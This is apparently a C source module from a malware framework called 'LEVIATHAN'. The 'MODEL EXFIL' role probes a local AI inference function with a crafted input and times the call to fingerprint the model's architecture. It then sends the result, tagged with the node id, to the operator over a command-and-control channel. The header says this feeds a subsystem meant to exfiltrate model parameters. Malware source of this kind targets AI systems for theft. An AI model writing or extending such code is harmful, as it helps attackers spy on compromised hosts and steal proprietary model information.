/*
 * LEVIATHAN — MODEL EXFIL (Tier 10, AI/ML Warfare)
 * Coordinator for AI-model parameter exfiltration. Periodically queries
 * lv_ai_llm_infer with a deliberately crafted input that lets us infer
 * the model's architecture (output dimension, transformer depth
 * approximated from response time), and ships the resulting
 * fingerprint to the operator for cataloging.
 *
 * Does NOT actually exfiltrate parameters — this role engineers the
 * input set that the parasite subsystem (ai_parasite/*) consumes.
 */

#include "../include/roles.h"

void lv_role_model_exfil(void) {
    /* Time the inference call so the operator-side tooling can derive
     * the model size from round-trip latency. */
    LARGE_INTEGER freq, t0, t1;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&t0);

    u8   input[64] = { 0 };
    *(u32 *)(input) = 0x4D455846;       /* "MEXF" */
    float output[8];
    lv_ai_llm_infer(input, sizeof(input), output, 8);

    QueryPerformanceCounter(&t1);
    u64 elapsed_ns = (u64)((t1.QuadPart - t0.QuadPart) * 1000000000ULL /
                            (u64)freq.QuadPart);

    /* Pack the inferred architecture skeleton: argmax of the output +
     * the latency. */
    u32 argmax = 0;
    for (u32 i = 1; i < 8; i++) {
        if (output[i] > output[argmax]) argmax = i;
    }

    u8 note[20];
    u32 p = 0;
    *(u32 *)(note + p) = 0x4D415854;       /* "MAXT" */
    p += 4;
    note[p++] = (u8)argmax;
    note[p++] = 0;       /* reserved */
    *(u64 *)(note + p) = elapsed_ns;
    p += 8;
    *(u32 *)(note + p) = g_state.node_id;
    p += 4;
    lv_c2_send(note, p);
}
